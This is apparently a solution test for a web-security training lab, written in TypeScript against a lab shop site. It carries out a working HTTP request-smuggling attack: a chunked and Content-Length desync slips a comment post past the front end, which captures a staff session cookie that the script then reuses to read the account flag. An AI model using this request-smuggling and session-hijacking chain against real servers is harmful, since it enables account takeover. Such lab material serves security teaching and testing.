import { assert, type Ctx } from '../../cli/harness.ts';
const send = async (c: Awaited<ReturnType<Ctx['enter']>>, request: string) => ({
  text: String((await c.post('/api/raw', { request })).json().response),
});
const size = (text: string) => Buffer.byteLength(text.replace(/\n/g, '\r\n'));

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const prefix = 'POST /comments HTTP/1.1\nHost: shop.example\nContent-Length: 140\n\ntext=';
  const body = '0\n\n' + prefix;
  await send(
    c,
    'POST / HTTP/1.1\nHost: shop.example\nContent-Length: ' +
      size(body) +
      '\nTransfer-Encoding: chunked\n\n' +
      body,
  );
  await c.post('/api/staff-visit', {});
  const comments = (await send(c, 'GET /comments HTTP/1.1\nHost: shop.example\n\n')).text;
  let session = /session=(\w{32})/.exec(comments)?.[1];
  if (!session)
    session = /session=(\w{32})/.exec(
      (await send(c, 'GET /comments HTTP/1.1\nHost: shop.example\n\n')).text,
    )?.[1];
  const r = await send(
    c,
    'GET /account HTTP/1.1\nHost: shop.example\nCookie: session=' + session + '\n\n',
  );
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
